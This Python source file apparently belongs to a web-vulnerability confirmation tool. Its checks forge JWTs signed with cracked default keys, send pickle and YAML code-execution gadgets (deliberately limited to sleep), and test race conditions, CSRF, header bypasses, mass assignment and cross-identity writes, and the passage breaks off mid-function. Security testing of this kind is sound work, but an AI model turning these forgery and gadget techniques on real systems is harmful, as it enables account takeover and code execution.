                  "your secret key", "your-secret-key", "mysecret", "secret_key", "verysecretkey", "super secret key", "super-secret-key"]
_HMAC_ALGS = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}


def _crack_hmac_key(token: str) -> str | None:
    """The key from `_WEAK_JWT_KEYS` that reproduces this token's HMAC signature, or None. Only HS256/384/512 are tried; `alg: none` or an asymmetric algorithm is a
    different weakness (`jwt_signature_not_verified` covers `none`)."""
    parts = token.split(".")
    if len(parts) != 3 or not all(parts[:2]):
        return None
    try:
        header = json.loads(_b64d(parts[0]))
    except (ValueError, json.JSONDecodeError):
        return None
    algo = _HMAC_ALGS.get(header.get("alg"))
    if algo is None:
        return None
    msg, sig = f"{parts[0]}.{parts[1]}".encode(), _b64d(parts[2])
    for key in _WEAK_JWT_KEYS:
        if hmac.compare_digest(hmac.new(key.encode(), msg, algo).digest(), sig):
            return key
    return None


def _mint(token: str, key: str, claims: dict) -> str:
    """A fresh JWT with the same header and payload as `token`, `claims` merged in (overriding any field they name), signed with `key`."""
    h, p, _ = token.split(".")
    header, payload = json.loads(_b64d(h)), json.loads(_b64d(p))
    payload.update(claims)
    h2, p2 = _b64e(json.dumps(header, separators=(",", ":")).encode()), _b64e(json.dumps(payload, separators=(",", ":")).encode())
    sig = hmac.new(key.encode(), f"{h2}.{p2}".encode(), _HMAC_ALGS[header["alg"]]).digest()
    return f"{h2}.{p2}.{_b64e(sig)}"


def jwt_weak_key_forgery(send: Callable[[str], Resp], token: str, claims: dict, repeats: int = REPEATS) -> OracleResult:
    """`send(token)`; `token` a real JWT this identity holds; `claims` fields to change in its payload (e.g. `{"sub": "admin"}`) to claim an identity never authenticated as.
    Cracks the token's HMAC signing key against a short list of default/example keys (CWE-321); if found, mints a token with `claims` applied, signed with the cracked key.
    The real token must be accepted (2xx) and a garbage token answered differently, else the endpoint does not check tokens at all. Confirmed when the forged token is
    accepted like the real one and unlike the garbage one, AND the response changes because of the forged claims (else forging proved nothing new), every time: the
    signature was checked against a key short enough to guess, not one only the server could know."""
    key = _crack_hmac_key(token)
    if key is None:
        return OracleResult("not_confirmed", "jwt_weak_key_forged", "the signing key is not one of a short list of default or example keys")
    real, junk = send(token), send("secai.invalid.token")
    if not 200 <= real.status < 300:
        return OracleResult("not_confirmed", "jwt_weak_key_forged", f"the real token was not accepted at this endpoint (status {real.status})")
    if not differs(real, junk):
        return OracleResult("not_confirmed", "jwt_weak_key_forged", "a garbage token is answered like the real one: the endpoint does not depend on the token")
    forged = _mint(token, key, claims)
    for _ in range(repeats):
        r = send(forged)
        if not (200 <= r.status < 300) or not differs(junk, r) or not differs(real, r):
            return OracleResult("not_confirmed", "jwt_weak_key_forged", f"a token forged with the cracked key {key!r} and claims {claims} was not accepted, "
                                "or answered exactly like the real token (forging it changed nothing to prove)")
    return OracleResult("confirmed", "jwt_weak_key_forged",
                        f"the signing key is {key!r} (one of a short list of default or example keys); a token forged with it and claims {claims} was accepted and "
                        f"answered differently from both the real token and a garbage one, {repeats}/{repeats} times",
                        artifact={"forged_token": forged, "signing_key": key, "claims": claims})


def _confirm_unauthorized_effect(before: Callable[[], Resp], attempt: Callable[[], Resp], verify: Callable[[], Resp], repeats: int,
                                 kind: str, confirmed_subject: str) -> OracleResult:
    """Shared shape behind `missing_role_check` and `csrf_missing`: a state-changing action sent exactly once (never repeated
    for proof - that would only risk a real side effect for nothing gained) under some condition that should have blocked it;
    `before()`/`verify()` read the real state around it, `before()` called twice first to measure its own noise so a changing
    timestamp or counter never looks like "the action worked". Confirmed only when the action looks accepted (2xx) AND the
    state genuinely changed, re-read `repeats` times to rule out a flaky response, not to repeat the attack. `before`/`verify`
    are called up to 2 + `repeats` times in total (the SAME callable in both callers) - they must themselves be a safe,
    idempotent read: a login attempt is fine, a write is not, or the "read" would mutate the very state it is measuring."""
    b1, b2 = before(), before()
    if differs(b1, b2):
        return OracleResult("not_confirmed", kind, "the state to verify against changes by itself between two reads with no action at all; no clean comparison")
    hit = attempt()
    if not 200 <= hit.status < 300:
        return OracleResult("not_confirmed", kind, f"the action was refused (status {hit.status}); no effect to check for")
    for _ in range(repeats):
        after = verify()
        if not differs(b2, after):
            return OracleResult("not_confirmed", kind, "the action was accepted, but the real state read afterwards is unchanged from before it")
    return OracleResult("confirmed", kind,
                        f"{confirmed_subject} returned {hit.status}, and the real state before/after it differs, {repeats}/{repeats} times: the action took effect")


def missing_role_check(before: Callable[[], Resp], attempt: Callable[[], Resp], verify: Callable[[], Resp], repeats: int = REPEATS) -> OracleResult:
    """A privileged, state-changing action (delete, promote, approve, ...) with no role/ownership check behind it. `before()` reads the real state as it is
    now, called twice to measure how much it moves on its own (a changing timestamp or counter must not look like "the action worked"). `attempt()` performs
    the action ONCE as an identity that should not be authorized for it (anonymous, or a non-privileged identity): a destructive action is never repeated for
    proof, that would only risk a real side effect for nothing gained. `verify()` re-reads the same real state afterwards (re-read `repeats` times to rule
    out a flaky response, not to repeat the attack). Confirmed when the attempt looks accepted (2xx) and the state genuinely changed: `verify()` differs from
    `before()` by more than the state's own noise, every time it is read."""
    return _confirm_unauthorized_effect(before, attempt, verify, repeats, "unauthorized_action_took_effect", "an unauthorized identity's action")


def csrf_missing(before: Callable[[], Resp], attempt: Callable[[], Resp], verify: Callable[[], Resp], repeats: int = REPEATS) -> OracleResult:
    """A state-changing action sent as the real, legitimately authenticated identity (the ambient session cookie is genuine -
    this is not about who is allowed; `missing_role_check` covers that), but with the request's Origin and Referer headers
    forged to an unrelated, attacker-controlled site - exactly what a plain cross-site `<form>` auto-submit or a no-cors
    `fetch()` produces (no CORS preflight is needed for a simple request: a form-encoded or plain-text body, GET/POST, no
    custom header). `before()`/`attempt()`/`verify()` have the same shape and the same once-only `attempt()` as
    `missing_role_check` (see `_confirm_unauthorized_effect`). Confirmed when the forged-origin request is accepted and the
    state genuinely changes: nothing in the exchange proved the request came from the site's own page, so a page on another
    origin could trigger the same effect with nothing but the ambient cookie. Idea from OWASP CSRFGuard's synchronizer-token
    model (BSD-3-Clause, OWASP/www-project-csrfguard: compare a request against what a legitimate same-origin one carries),
    read for the mental model only, nothing copied - CSRFGuard's own check is a Java servlet filter, not a request oracle.
    Says nothing about a defence this exchange never tested (a SameSite cookie, a token elsewhere in the body) - only that
    Origin/Referer forgery alone was not stopped."""
    return _confirm_unauthorized_effect(before, attempt, verify, repeats, "csrf_not_enforced",
                                        "a request bearing a forged, cross-site Origin/Referer")


DEFAULT_RACE_PARALLEL = 10


def race_condition(attempt: Callable[[], Resp], control: Callable[[], Resp], parallel: int = DEFAULT_RACE_PARALLEL) -> OracleResult:
    """A limited-use action (redeem a coupon once, apply a discount once, claim a one-time reward) fired `parallel` times AT
    ONCE from separate threads - the "single-packet" technique real race-condition testing uses, because a serial,
    one-request-at-a-time agent loop can never land two requests inside the same narrow check-then-act window a TOCTOU bug
    needs. `control()` sends the SAME kind of request against a resource already known to be exhausted or invalid (an
    already-used code, a depleted balance) - sent ONCE, alone, never concurrently - so the oracle has a real example of
    what a correctly REJECTED attempt looks like. Confirmed when 2 or more of the `parallel` concurrent attempts come back
    UNLIKE that rejected control (each looking like it succeeded), for an action business logic should allow to succeed at
    most once: more than one request got through the server's check-then-act window. Exactly one success and the rest
    looking like the rejected control is the correct, secure outcome, and is `not_confirmed` - as is zero successes (the
    resource was already unusable before the race even started, so nothing was being contended for)."""
    c1, c2 = control(), control()
    if differs(c1, c2):
        return OracleResult("not_confirmed", "race_condition_toctou",
                            "the rejected-control response itself varies between two calls with no concurrency involved; no clean comparison")

    def _attempt_or_rejected() -> Resp:
        try:
            return attempt()
        except Exception:
            return c2           # e.g. the request budget ran out mid-race: not a success, treated like the rejected control, never raised

    with ThreadPoolExecutor(max_workers=parallel) as pool:
        hits = list(pool.map(lambda _: _attempt_or_rejected(), range(parallel)))
    # A 5xx or 429 under load also differs from the rejected control, but is not a success: counting it made an
    # overloaded or rate-limited endpoint look raced (found 2026-12-07). Only a non-error answer counts.
    succeeded = sum(1 for h in hits if h.status < 400 and differs(h, c2))
    if succeeded >= 2:
        return OracleResult("confirmed", "race_condition_toctou",
                            f"{succeeded} of {parallel} concurrent attempts at a single-use action each came back unlike the rejected control "
                            "(each looking like it succeeded): more than one got through the check-then-act window at once")
    return OracleResult("not_confirmed", "race_condition_toctou",
                        f"{succeeded} of {parallel} concurrent attempts looked like they succeeded; at most one succeeding is the correct, "
                        "serialized outcome")


def boundary_value_accepted(send: Callable[[str], Resp], base: str, boundary: str, repeats: int = REPEATS) -> OracleResult:
    """`send(value)`, exactly like `sql_boolean`/`xpath_injection` - the same differential, over a business rule instead
    of a SQL or XPath condition. The oracle itself knows nothing about shops, votes, transfers or any other domain: the
    model names `base` (a value it believes is within whatever implicit rule this parameter should enforce - a quantity
    of 1, a discount of 10) and `boundary` (one that should violate it - negative, zero, far past a stated limit, over
    100%, whatever the hypothesis is); the oracle only confirms whether the server's real output actually moved with
    `boundary` the way it would if the value were genuinely used, unclamped, rather than rejected or silently capped
    back to something safe. Confirmed when `boundary` is accepted (status under 400) and the response differs from
    `base`'s by more than the page's own noise (measured the same way `sql_boolean` measures it), every time. This
    proves the parameter has no server-side range check and the out-of-rule value reached a real computation - it
    does not by itself prove the computed result was something a reasonable business rule would call harmful (a
    negative total, a free item, over-selling stock); that reading is the model's, same as reflection's raw tag
    proves the value is unescaped without itself proving a browser would execute it."""
    base_resp = send(base)
    if base_resp.status >= 400:
        return OracleResult("not_confirmed", "boundary_value_accepted", f"the normal value {base!r} was itself rejected (status {base_resp.status}); no clean baseline")
    noise = _noise(send, base, base_resp)
    if noise > MAX_NOISE:
        return OracleResult("not_confirmed", "boundary_value_accepted",
                            f"the baseline answers differently from one request to the next (length moves by {noise:.0%}), so a difference under the boundary value would prove nothing")
    margin = max(LENGTH_RATIO, 2 * noise)
    wn = _word_noise(send, base, base_resp)
    for _ in range(repeats):
        hit = send(boundary)
        if hit.status >= 400:
            return OracleResult("not_confirmed", "boundary_value_accepted", f"the boundary value {boundary!r} was rejected (status {hit.status}): the server does validate it")
        if not _differs_by(base_resp, hit, margin, max(wn, 0)):
            return OracleResult("not_confirmed", "boundary_value_accepted",
                                f"the boundary value {boundary!r} answers like the normal value {base!r}: nothing shows it was applied differently (clamped back to "
                                "something safe, or this parameter does not affect this response at all)")
    return OracleResult("confirmed", "boundary_value_accepted",
                        f"the boundary value {boundary!r} was accepted (status under 400) and the response differs from the normal value {base!r}'s, "
                        f"{repeats}/{repeats} times: nothing clamped or rejected it")


_DESERIALIZATION_DELAY = 3.0    # long enough to separate cleanly from ordinary response time; short enough not to make a scan slow
_DESERIALIZATION_NOISE_SAMPLES = 2


def _sleep_gadget(seconds: float) -> bytes:
    """Pickle bytes whose __reduce__ calls time.sleep(seconds) when unpickled - proof that the server ran code named inside the data,
    with a delay as the only effect: nothing destructive, nothing that touches the target's own state."""
    class _Gadget:
        def __reduce__(self):
            return (time.sleep, (seconds,))
    return pickle.dumps(_Gadget())


def _harmless_gadget() -> bytes:
    """A pickle of the same shape (a __reduce__ call) but to something instant and inert, so a timing difference proves the slept
    call specifically ran, not just that 'any __reduce__ costs time'."""
    class _Gadget:
        def __reduce__(self):
            return (len, ((1, 2, 3),))
    return pickle.dumps(_Gadget())


def _timing_gadget_oracle(send: Callable[[object], Resp], sleep_payload: object, harmless_payload: object,
                          kind: str, fmt: str, seconds: float, repeats: int) -> OracleResult:
    """Shared timing-differential core for code-on-parse bugs (pickle, YAML, ...). `send(payload)` delivers one payload
    and returns the response. The sleeping payload invokes sleep(`seconds`) if and only if the server EXECUTES a function
    named inside the parsed data; a same-shape harmless payload (instant) is the control, so a slow response from parsing
    any object is not mistaken for a confirmation. Confirmed only when the sleeper takes most of `seconds` longer than both
    the baseline and the control, every time - a plain/safe parser never runs the named function, so it cannot be made to wait."""
    noise = []
    for _ in range(_DESERIALIZATION_NOISE_SAMPLES):
        t0 = time.monotonic()
        send(harmless_payload)
        noise.append(time.monotonic() - t0)
    baseline = max(noise)
    if baseline > seconds * 0.3:
        return OracleResult("not_confirmed", kind,
                            f"the baseline response already takes {baseline:.1f}s on its own; a {seconds:.0f}s delay would not be a clean signal")
    for _ in range(repeats):
        t0 = time.monotonic()
        send(sleep_payload)
        hit_elapsed = time.monotonic() - t0
        t1 = time.monotonic()
        send(harmless_payload)
        ctrl_elapsed = time.monotonic() - t1
        if hit_elapsed < baseline + seconds * 0.6 or ctrl_elapsed > baseline + seconds * 0.3:
            return OracleResult("not_confirmed", kind,
                                f"a {fmt} payload invoking sleep({seconds:.0f}) took {hit_elapsed:.1f}s and a same-shape harmless one took "
                                f"{ctrl_elapsed:.1f}s (baseline {baseline:.1f}s): no clean separation")
    return OracleResult("confirmed", kind,
                        f"a {fmt} payload that invokes sleep({seconds:.0f}) made the response take {seconds:.0f}s longer than the baseline, "
                        f"{repeats}/{repeats} times, while a same-shape harmless payload did not: the server executed a function named inside "
                        f"the {fmt} it parsed")


def insecure_deserialization(send: Callable[[bytes], Resp], seconds: float = _DESERIALIZATION_DELAY, repeats: int = REPEATS) -> OracleResult:
    """`send(payload)` posts raw bytes as the body (e.g. to an endpoint that calls pickle.loads on it) and returns the response. A gadget
    object whose __reduce__ calls time.sleep(seconds) on unpickling is the payload - never a destructive action, only a delay that only
    code execution can produce; a harmless gadget of the same shape (__reduce__ to len()) is the control, so a slow response from
    deserialising ANY object does not look like a confirmation."""
    return _timing_gadget_oracle(send, _sleep_gadget(seconds), _harmless_gadget(),
                                 "unsafe_deserialization_gadget_executed", "pickle", seconds, repeats)


def _yaml_sleep_payload(seconds: float) -> str:
    """A YAML document that, under an unsafe loader (PyYAML's yaml.load before 5.1, or FullLoader-less load), constructs an object by
    calling time.sleep(seconds) - the canonical `!!python/object/apply` tag. Only a loader that executes tags named in the data runs it."""
    return f"!!python/object/apply:time.sleep [{seconds}]\n"


def _yaml_harmless_payload() -> str:
    """The same `!!python/object/apply:time.sleep` shape but with argument 0: instant, inert, and - being the SAME call - it proves a
    confirmed timing gap comes from the argument the server actually ran, not merely from constructing an apply node."""
    return "!!python/object/apply:time.sleep [0]\n"


def yaml_deserialization(send: Callable[[str], Resp], seconds: float = _DESERIALIZATION_DELAY, repeats: int = REPEATS) -> OracleResult:
    """`send(yaml_text)` delivers a YAML document (as a body param, a multipart file, or a raw body - the caller decides how) to an
    endpoint that calls yaml.load on it, and returns the response. A `!!python/object/apply:time.sleep [seconds]` document is the payload;
    the same tag with argument 0 is the instant control. Confirmed only when the sleeping document consistently delays the response and the
    zero-second one does not: a safe loader (safe_load / FullLoader) ignores the apply tag and cannot be made to wait. CWE-502, the YAML
    counterpart of insecure_deserialization (which only covers pickle)."""
    return _timing_gadget_oracle(send, _yaml_sleep_payload(seconds), _yaml_harmless_payload(),
                                 "unsafe_yaml_deserialization", "YAML", seconds, repeats)


def _luhn_ok(digits: str) -> bool:
    """The Luhn check digit algorithm (ISO/IEC 7812): every real payment-card number satisfies it. Used to tell a card number
    apart from an arbitrary run of digits, so detection is arithmetic, not a guess."""
    total, alt = 0, False
    for ch in reversed(digits):
        n = ord(ch) - 48
        if alt:
            n *= 2
            if n > 9:
                n -= 9
        total += n
        alt = not alt
    return total % 10 == 0


# A run of 13-19 digits (optionally grouped by single spaces or dashes), not touching other digits. Card length range.
_CARD_RE = re.compile(r"(?<![0-9])(?:[0-9][ -]?){13,19}(?![0-9])")


def _find_card(body: str) -> str | None:
    """Return the first substring of `body` that looks like a real, unmasked payment-card number: 13-19 digits, a Major Industry
    Identifier first digit of 3-6 (travel/Visa/Mastercard/Discover - the range real cards use), and a valid Luhn check digit.
    Prefix + length + Luhn together is the standard card-detection heuristic (what DLP tools use); it will not fire on an ordinary
    id or amount, which almost never satisfies Luhn AND starts 3-6 AND is that long."""
    for m in _CARD_RE.finditer(body):
        digits = m.group().replace(" ", "").replace("-", "")
        if 13 <= len(digits) <= 19 and digits[0] in "3456" and _luhn_ok(digits):
            return digits
    return None


def sensitive_data_exposure(send: Callable[[], Resp], marker: str = "", repeats: int = REPEATS) -> OracleResult:
    """`send()` fetches a response; confirmed when it returns sensitive data in clear - either a full, unmasked, Luhn-valid payment
    card number (PAN), or, if `marker` is given, that exact literal (a key, hash, SSN, or other secret the agent already knows is
    sensitive and should not be in a body). A PAN handed back unmasked is CWE-200/312 whoever reads it; the Luhn + prefix + length
    test makes PAN detection deterministic rather than a guess. Re-read `repeats` times and confirmed only if the SAME value comes
    back each time, so a number that appears once by coincidence is never taken for a stably stored secret."""
    found: str | None = None
    for _ in range(max(1, repeats)):
        r = send()
        body = r.text or ""
        hit = marker if (marker and marker in body) else _find_card(body)
        if not hit:
            return OracleResult("not_confirmed", "sensitive_data_exposed",
                                "no unmasked card number" + (" or given marker" if marker else "") + " found in the response")
        if found is not None and found != hit:
            return OracleResult("not_confirmed", "sensitive_data_exposed",
                                "a different value matched on re-read: not a stable stored secret")
        found = hit
    assert found is not None
    shown = found if (marker and found == marker) else (found[:6] + "…" + found[-4:])   # mask the PAN in our OWN report
    what = "the sensitive marker" if (marker and found == marker) else "a full, unmasked, Luhn-valid card number"
    return OracleResult("confirmed", "sensitive_data_exposed",
                        f"the response returns {what} in clear ({shown}): sensitive data exposed, CWE-200/312")


def graphql_introspection(send: Callable[[str], Resp], repeats: int = REPEATS) -> OracleResult:
    """`send(query)` posts a GraphQL query string (as `{"query": ...}`) to a GraphQL endpoint and returns the response. The
    standard `__schema` introspection query, against a control query naming a field that cannot exist. Confirmed when the
    schema query returns real type/field names and the control errors (or returns no schema), every time - so an endpoint
    that merely echoes or always answers something does not count. Idea from graphql-cop (MIT, dolevf/graphql-cop,
    lib/tests/info_introspect.py: query `__schema { types { name fields { name } } }`, confirmed if the response holds
    real types), with the control added here."""
    introspect_q = "query secai_cop { __schema { types { name fields { name } } } }"
    bogus_q = "query secai_cop { __schema { secaiNotARealFieldXyz } }"
    for _ in range(repeats):
        hit = send(introspect_q)
        try:
            types = (json.loads(hit.text).get("data") or {}).get("__schema", {}).get("types")
        except (ValueError, AttributeError):
            types = None
        if not types:
            return OracleResult("not_confirmed", "graphql_introspection_enabled", "the introspection query returned no schema types")
        ctrl = send(bogus_q)
        if not differs(hit, ctrl):
            return OracleResult("not_confirmed", "graphql_introspection_enabled",
                                "a query naming a field that cannot exist answers just like the real schema query: the response does not depend on the query")
    return OracleResult("confirmed", "graphql_introspection_enabled",
                        f"the standard __schema introspection query returned real type/field names, {repeats}/{repeats} times, and a query naming "
                        "a field that cannot exist answered differently both times: the schema is exposed")


def graphql_mutation_over_get(send: Callable[[str], Resp], repeats: int = REPEATS) -> OracleResult:
    """`send(query)` sends a GraphQL query string as the `query` parameter of a GET request (not a POST body) and returns
    the response. A harmless mutation, against a control mutation naming a field that cannot exist. Confirmed when the
    mutation executes over GET (its data comes back) and the control does not, every time: a mutation reachable over GET
    can be triggered cross-site with a plain `<img>`/`<form>` navigation - no CORS preflight, no same-site cookie rule most
    browsers apply only to POST - a CSRF-class weakness whatever the mutation itself does. Idea from graphql-cop (MIT,
    dolevf/graphql-cop, lib/tests/info_get_based_mutation.py), with the control added here."""
    mutation_q, bogus_q = "mutation secai_cop { __typename }", "mutation secai_cop { secaiNotARealFieldXyz }"
    for _ in range(repeats):
        hit = send(mutation_q)
        try:
            hit_data = json.loads(hit.text).get("data")
        except (ValueError, AttributeError):
            hit_data = None
        if not hit_data:
            return OracleResult("not_confirmed", "mutation_executes_over_get", "the mutation sent as a GET request was not accepted")
        ctrl = send(bogus_q)
        if not differs(hit, ctrl):
            return OracleResult("not_confirmed", "mutation_executes_over_get",
                                "a GET request with a mutation naming a field that cannot exist answers just like the real one: the response "
                                "does not depend on the query")
    return OracleResult("confirmed", "mutation_executes_over_get",
                        f"a mutation sent as a GET request executed and returned data, {repeats}/{repeats} times, while the same request naming a "
                        "field that cannot exist did not: this mutation can be triggered cross-site with no preflight")


def trusted_header_bypass(with_header: Callable[[], Resp], without_header: Callable[[], Resp], repeats: int = REPEATS) -> OracleResult:
    """`with_header()` repeats the SAME request as `without_header()` but with one extra header set (e.g. `X-Forwarded-For: 127.0.0.1`,
    `X-Internal: true`) that a hypothesis says the backend trusts instead of checking who is actually calling. Confirmed when `with_header()`
    returns a real, privileged response (2xx, a non-empty body) and `without_header()` is explicitly denied (401/403), every time: a path that
    answers 2xx either way is not gated at all (the header proved nothing), and one that denies both is not bypassed by this header. Idea from
    pentest-ai (MIT, 0xSteph/pentest-ai `engine/oracles.py` `_build_trusted_header_oracle`: the with-header-vs-without-header differential,
    abstaining when a path returns 200 to both so an ungated path is never reported as a bypass), rewritten here over secai's own `send`/`Resp`
    oracle shape."""
    for _ in range(repeats):
        with_r, without_r = with_header(), without_header()
        if not (200 <= with_r.status < 300 and with_r.text):
            return OracleResult("not_confirmed", "trusted_header_bypass", f"with the header set, the response is not a real, privileged one (status {with_r.status})")
        if without_r.status not in (401, 403):
            return OracleResult("not_confirmed", "trusted_header_bypass", f"without the header, the request is not denied (status {without_r.status}): this path may not be gated at all")
    return OracleResult("confirmed", "trusted_header_bypass",
                        f"with the header set the response was privileged (2xx, non-empty) and without it the request was denied (401/403), {repeats}/{repeats} "
                        "times: the backend trusts a client-settable header for authorization")


def host_header_poisoning(poisoned: Callable[[str], Resp], without_override: Callable[[], Resp], repeats: int = REPEATS) -> OracleResult:
    """`poisoned(host)` sends a request whose host-override header (`Host`, `X-Forwarded-Host`...) carries a fresh, attacker-controlled `host`
    this call mints itself each repeat, and returns a response from a target a hypothesis says builds a link (a password-reset URL, a redirect,
    a cache key) from that header. `without_override()` sends the same request with no override at all. Confirmed when `host` turns up verbatim
    in `poisoned(host)`'s body or headers and does NOT turn up anywhere in `without_override()`'s, every time: a target that builds the link from
    some override regardless of whether one was sent would fail the second half (the fresh host from THIS repeat is absent only because
    `without_override()` never saw it, not because nothing was ever trusted), and one the override never reaches fails the first. Idea from
    pentest-ai (MIT, 0xSteph/pentest-ai `engine/oracles.py` `_build_host_header_oracle`: the poisoned-vs-legitimate differential on whatever the
    override reaches), rewritten here over secai's own `send`/`Resp` oracle shape."""
    def _holds(r: Resp, needle: str) -> bool:
        return needle in r.text or any(needle in v for v in (r.headers or {}).values())
    for _ in range(repeats):
        host = f"{canary()}.example"
        p, c = poisoned(host), without_override()
        if not _holds(p, host):
            return OracleResult("not_confirmed", "host_header_poisoning", "the attacker host does not appear anywhere in the response: this request does not reach whatever builds the link")
        if _holds(c, host):
            return OracleResult("not_confirmed", "host_header_poisoning", "the same fresh attacker host appears even without the override header: no clean comparison")
    return OracleResult("confirmed", "host_header_poisoning",
                        f"the attacker host reflected back WITH the override header and was absent WITHOUT it, {repeats}/{repeats} times: the target "
                        "trusts a client-settable host header to build this link")


def mass_assignment(before: Callable[[], Resp], privileged_write: Callable[[], Resp], control_write: Callable[[], Resp], marker: str,
                    repeats: int = REPEATS) -> OracleResult:
    """`before()` reads the identity's own record as it stands now (called twice, to rule out a record that already carries `marker` or that
    changes on its own). `privileged_write()` sends a request this identity IS authorized to send (its own profile or order, a self-service
    update), carrying a normally-server-only field at a privileged value, and returns the READ-BACK of that same record afterwards - not the
    write's own response, since a server that silently strips the field still answers 200 to the write itself. `control_write()` does the same
    write-then-read-back cycle but with an ordinary, non-privileged value for the SAME field, to rule out a page that happens to contain `marker`
    for an unrelated reason, or an account that was already privileged before either write. `marker` is the literal text (e.g. `"role": "admin"`,
    exactly as this API renders it) that would appear in the read-back ONLY if the privileged value took effect. Confirmed when `marker` is absent
    from both `before()` reads, absent from `control_write()`'s read-back, and present in `privileged_write()`'s read-back, every time: a field the
    client should never be able to set was bound anyway. Idea from pentest-ai (MIT, 0xSteph/pentest-ai `engine/oracles.py`
    `_build_mass_assignment_oracle`: a privileged-vs-control differential on re-read, with a fresh, never-already-privileged principal so the
    escalation is proven self-inflicted), rewritten here over secai's own `send`/`Resp` oracle shape."""
    b1, b2 = before(), before()
    if marker in b1.text or marker in b2.text:
        return OracleResult("not_confirmed", "mass_assignment", f"{marker!r} already appears before any write: no clean baseline")
    if differs(b1, b2):
        return OracleResult("not_confirmed", "mass_assignment", "the record to verify against changes by itself between two reads with no write at all; no clean comparison")
    for _ in range(repeats):
        ctrl = control_write()
        if marker in ctrl.text:
            return OracleResult("not_confirmed", "mass_assignment",
                                f"{marker!r} appears even after writing an ordinary value for the same field: it does not indicate the privileged value took effect")
        hit = privileged_write()
        if marker not in hit.text:
            return OracleResult("not_confirmed", "mass_assignment", f"{marker!r} does not appear after the privileged write: the field was likely stripped or ignored")
    control_write()     # leave the record as the harmless control value left it, not the privileged one the last repeat just proved sticks
    return OracleResult("confirmed", "mass_assignment",
                        f"{marker!r} is absent before any write and after an ordinary write of the same field, but present after writing the privileged "
                        f"value, {repeats}/{repeats} times: the client controls a field it should not")


def cross_identity_write(before: Callable[[], Resp], attacker_write: Callable[[], Resp], owner_read: Callable[[], Resp], marker: str,
                         repeats: int = REPEATS) -> OracleResult:
    """`mass_assignment`'s and `cross_identity_read`'s write-side counterpart, for an app whose READ route checks ownership but whose WRITE
    route does not (XBEN-005-24, 2026-11-24: GET /edit_profile/{id} rejects a mismatched id, POST /edit_profile/{id} never compares it at
    all - so a real agent run's GET-based checks, `cross_identity_read` and `boundary_value_accepted` against the same path, all correctly
    came back blocked, and the oracle that would have proven the actual hole did not exist yet). `before()` is the OWNER reading its OWN
    object as it stands now (called twice, to rule out a record that already carries `marker` or changes on its own - same discipline as
    `mass_assignment`). `attacker_write()` sends a write ONCE, as a DIFFERENT identity, to the owner's object (its id in the path or body),
    carrying the field `marker` names at the value that would produce it: a state-changing write is never repeated for proof, only its real
    effect is re-read. `owner_read()` (the same callable as `before`, called again) re-reads the owner's own object afterwards, `repeats`
    times, to rule out a flaky response. Confirmed only when `marker` is absent from both `before()` reads and present in every
    `owner_read()` taken after the write: a write sent under one identity altered a record another identity owns, with nothing between
    them checking that. `not_confirmed` if the write itself was refused (the ownership check may simply live on the write path too) or if
    `marker` never reaches the owner's own read (the field was stripped, or the write missed the owner's object - a wiring mistake, not
    evidence the weakness is absent)."""
    b1, b2 = before(), before()
    if marker in b1.text or marker in b2.text:
        return OracleResult("not_confirmed", "cross_identity_write", f"{marker!r} already appears in the owner's record before any write: no clean baseline")
    if differs(b1, b2):
        return OracleResult("not_confirmed", "cross_identity_write", "the owner's own record changes by itself between two reads with no write at all; no clean comparison")
    hit = attacker_write()
    if not 200 <= hit.status < 300:
        return OracleResult("not_confirmed", "cross_identity_write", f"the attacker identity's write was refused (status {hit.status}); no effect to check for")
    for _ in range(repeats):
        after = owner_read()
        if marker not in after.text:
            return OracleResult("not_confirmed", "cross_identity_write",
                                f"the write was accepted, but {marker!r} does not appear in the owner's own record afterwards")
    return OracleResult("confirmed", "cross_identity_write",
                        f"{marker!r} is absent from the owner's record before any write, the attacker identity's write was accepted, and "
                        f"{marker!r} appears in the owner's own record afterwards, {repeats}/{repeats} times: a write made as one identity "
                        "altered a record another identity owns")


# A comma inside a Set-Cookie value splits two cookies ONLY when several raw Set-Cookie response headers were joined into one string by
# the transport (RFC 2616/6265 both call this legal, and many simple `.get()`-style header accessors do it) - but an `Expires=Wed, 21-Oct-2026
# 07:28:00 GMT` attribute also contains a comma, and must not be mistaken for a cookie boundary. The two are told apart by what follows the
# comma: a real cookie boundary is immediately followed by a token (RFC 6265's cookie-name charset) and then `=`, with nothing else between -
# an Expires date's comma is followed by a space and a day number that is never itself followed by `=`.
_COOKIE_BOUNDARY = re.compile(r",(?=\s*[A-Za-z0-9!#$%&'*+\-.^_`|~]+=)")


def _cookie_entries(set_cookie_header: str) -> list[str]:
    """One or more `name=value; attr; attr...` entries out of a (possibly multi-cookie, comma-joined) Set-Cookie header value."""
    return [c.strip() for c in _COOKIE_BOUNDARY.split(set_cookie_header) if c.strip()]


def _find_cookie_entry(set_cookie_header: str, name: str) -> str | None:
    for entry in _cookie_entries(set_cookie_header):
        if entry.split("=", 1)[0].strip().lower() == name.lower():
            return entry
    return None


def _cookie_attr_present(entry: str, attr: str) -> bool:
    """Whether `entry` carries `attr` as a standalone, flag-form attribute (`; Secure`, any case) - never a substring match, so a cookie
    whose VALUE happens to contain the word (`session=secure_abc123`) or a same-named but unrelated attribute-value pair is not mistaken
    for the flag: the entry is split on `;` first, the leading `name=value` pair is skipped, and each remaining segment is compared whole,
    trimmed, case-insensitively, to `attr`."""
    return any(seg.strip().lower() == attr.lower() for seg in entry.split(";")[1:])


def cookie_missing_secure_flag(send: Callable[[], Resp], cookie_name: str, repeats: int = REPEATS) -> OracleResult:
    """`send()` performs the SAME request a hypothesis says sets `cookie_name` (a login, a request that starts a session) and returns the
    response - called `repeats` times, never varying anything about the request, since this is not a payload-and-differential confirmation
    like the rest of this module: it is a direct, static read of one attribute RFC 6265 defines for exactly this purpose. Confirmed when the
    cookie's Set-Cookie entry is present but carries no `Secure` attribute, every time: a cookie issued without it may be sent back by the
    browser over a plain HTTP connection too, however it was first set, so anyone positioned on the network between the browser and the
    server can read or replace it (CWE-614) - true of the cookie as issued, whatever scheme this oracle's own request happened to use to
    observe it, same as `reflection` proves a value is unescaped without itself proving a browser executes it. Says nothing about `HttpOnly`
    (a different weakness, CWE-1004) or `SameSite` - only `Secure`, so one `kind` is never evidence for two different CWEs. Handles a
    transport that joins several Set-Cookie response headers into one comma-separated string (legal, and common): the right cookie's own
    entry is located by name first, and the flag is read from that entry alone, so a DIFFERENT cookie on the same response carrying
    `Secure` cannot make this one look safe. Not_confirmed, not proof of safety, when the cookie never appears in the response at all (the
    hypothesis may be naming the wrong request) or when whether `Secure` is present changes between calls (not a stable signal)."""
    seen: list[str] = []
    for _ in range(repeats):
        resp = send()
